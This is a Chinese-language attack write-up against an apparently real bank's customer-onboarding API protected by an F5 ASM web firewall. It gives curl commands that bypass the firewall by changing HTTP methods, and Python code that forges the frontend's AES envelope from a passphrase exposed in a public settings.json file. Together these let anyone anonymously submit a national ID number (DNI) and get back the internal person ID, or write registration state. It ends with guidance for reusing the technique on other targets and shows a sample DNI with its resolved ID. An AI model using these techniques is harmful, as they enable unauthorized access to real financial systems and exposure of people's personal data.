# F5 ASM 按「URL×方法」拦截 → PATCH 绕过 + 自造 AES 信封匿名解析 DNI→id_persona

实测目标：`https://<TARGET_HOST>/onboarding/api/v1.0/`（数字开户 SPA，前置 F5 BIG-IP ASM）
验证时间：2026-11-08；执行机 Linux + curl 7.81，`--noproxy '*'`，限速 3s/请求。

## 0. 前置条件

- 无需账号 / Cookie / token；只需要目标可达。
- 前端 SPA 的运行时配置可匿名读：`/onboarding/assets/environment-specific-settings/settings.json`（含 `leds`）。
- 后端为 `/onboarding/api/v1.0/` 下 REST 风格路由，查询参数含 `canal`、`deal`。
- 请求头 `session-id` 填任意 UUIDv4 即可被接受（服务端不校验其与身份绑定）。

## 1. 基线：确认「被 WAF 拦」而不是「接口不存在」

```bash
curl -sS --noproxy '*' \
  -o /dev/null -w '%{http_code}|%{size_download}|%{content_type}\n' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  'https://<TARGET_HOST>/onboarding/api/v1.0/registro/estado'
```

实测回显：

```
200|9819|text/html      ← 正文为「Solicitud Rechazada」拦截页
```

同类对照（都返回同一份 9819B 拦截页）：

- `GET /onboarding/api/v1.0/registro/estado`
- `POST /onboarding/api/v1.0/registro/estado`，body `{"estado":"ZZ"}`
- 上述两发无论带不带 `session-id` 都一样

> 判据：固定字节数 + `text/html` + 拦截文案 = 边缘 ASM 拦截页。**不要**把它当成「接口不存在（404）」或「方法不允许（405）」。

## 2. 核心：同一 URL 换 HTTP 方法即穿透

```http
PATCH /onboarding/api/v1.0/registro/estado HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/json
session-id: <任意 UUIDv4>
X-Id-Persona: <目标 id_persona>

{"estado":"ZZ"}
```

实测回显：

```
HTTP/1.1 202 Accepted
Content-Length: 0
X-Request-Id: 39a8925b7821f849cfd99a0c503f7ee0
```

> 判据：`202` + 长度 0 + 有应用层 `X-Request-Id` = 请求到达后端且被业务受理，不是 ASM 拦截页。

可批量对照的方法矩阵：

```bash
for M in PATCH PUT DELETE HEAD OPTIONS; do
  printf '%-8s ' "$M"
  curl -sS --noproxy '*' -X "$M" -o /dev/null \
    -w '%{http_code}|%{size_download}\n' \
    -H 'Content-Type: application/json' \
    -H "session-id: $(python3 -c 'import uuid;print(uuid.uuid4())')" \
    -H 'X-Id-Persona: <id_persona>' \
    --data-binary '{"estado":"ZZ"}' \
    'https://<TARGET_HOST>/onboarding/api/v1.0/registro/estado'
  sleep 3
done
```

补充变体（任一命中即说明策略按方法/规范化形态判定，而非按业务鉴权）：

- `X-HTTP-Method-Override: PATCH`、`_method=PATCH`（form 体）
- 方法名大小写变体、路径尾缀 `;`、`%20`（`--path-as-is`）
- 同族路径换方法：`/personas/<id>`、`/logging` 等

## 3. 兄弟路径确认不在策略覆盖内（只读）

```http
GET /onboarding/api/v1.0/personas/<id_persona> HTTP/1.1
Host: <TARGET_HOST>
```

实测回显：

```
HTTP/1.1 500 Internal Server Error
Content-Type: application/problem+json

{"...":"No se encontró sesión para el token indicado"}
```

> 到后端了（若是 ASM 拦截会是 9819B text/html）。说明 `/personas/*` 这一族同样不受该策略保护。

## 4. 自造 AES 信封：匿名把 DNI 变成「合法加密字段」

### 4.1 取口令

```http
GET /onboarding/assets/environment-specific-settings/settings.json HTTP/1.1
Host: <TARGET_HOST>
```

响应约 1.2KB JSON，键含 `backendUrl`、`leds`、`facePhidKey`、`apiKey`、`projectId` 等。
`leds` 只是口令，**最终 key = SHA-256(leds)**。

### 4.2 信封格式（前端 WebCrypto 复刻）

```
key   = SHA-256(leds)                      # 32B，按 AES-256 用
iv    = 随机 16B
value = iv.hex()（32 字符） + base64( AES-256-CBC-PKCS7(key, 明文) )
```

```python
import hashlib, os, base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

def envelope(plain: str, passphrase: str) -> str:
    key = hashlib.sha256(passphrase.encode()).digest()
    iv  = os.urandom(16)
    p = padding.PKCS7(128).padder()
    data = p.update(plain.encode()) + p.finalize()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = e.update(data) + e.finalize()
    return iv.hex() + base64.b64encode(ct).decode()

print(envelope("28284027", "<settings.json 中的 leds>"))
```

### 4.3 投递

```http
POST /onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999 HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/json
session-id: <任意 UUIDv4>

{"numero_documento":"<ENC DNI>","email":"<ENC>","telefono":{"numero":"<ENC>"}}
```

实测回显（409 Conflict，业务错误体里回显真实 id_persona）：

```json
{"estado":"Conflict","codigo":409,
 "errores":[{"detalle":"Rechazo de onboarding para la persona '13007904' ... 'No tiene cuentas para activar.'"}]}
```

> 输入 DNI `28284027` → 服务端解密后解析出 `id_persona=13007904`。
> 判据：响应是业务 JSON（不是 9819B 拦截页），且 `detalle` 中出现目标人的真实 `id_persona`。

## 5. 影响

- **匿名身份解析**：`DNI → id_persona`，无需登录，可作为后续越权/枚举的输入。
- **匿名写面**：`/registro/estado` 用 PATCH 即可被 202 受理（业务状态写入），拦截层未覆盖。
- **PII 接口外露**：`/personas/{id}`、`/consulta-oferta` 全在 ASM 策略之外。
- **加密层不构成边界**：密钥来源公开，任何匿名者都能构造服务端认可的「加密」报文。

## 6. 通用化要点（换目标怎么用）

1. 见到固定长度 HTML 拦截页 → 先把它当「策略命中」，用 `GET` 做基线定字节数。
2. 对同一路径枚举方法（PATCH/PUT/DELETE/HEAD/OPTIONS）+ 方法覆盖头 + 路径规范化变体；
   ASM 策略常按「URL × method」显式配置，新增/遗漏的方法就是缺口。
3. 判「到后端」的标准：响应不再是指纹固定的 HTML，而是 JSON/202/业务错误，且带应用层请求 ID。
4. 一旦有前端配置泄露（settings.json / env.js / config.js），优先看加密口令与算法，
   自造信封往往能把「只读探测」升级成「写接口 + PII 回显」。

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| 9819B text/html | 该方法仍在 ASM 策略内；继续换方法/覆盖头/路径形态，别判成 404 |
| 405 / 200 空体 | 网关或后端路由不支持该方法，非绕过成功 |
| 202 但正文是 HTML | 可能命中网关兜底；要以 `Content-Length: 0 + X-Request-Id` 为准 |
| 全部 4xx 参数错误 | `session-id` 缺失或非 UUID、`X-Id-Persona`/`canal`/`deal` 与前端不一致 |
| 解密报错 / BadPadding | 取错口令键（应是 `leds`）、未做 SHA-256、IV 非 32 位 hex、密文非 PKCS7 |
| 偶发 502/连接重置 | 频率过高，降到 3s/请求单发 |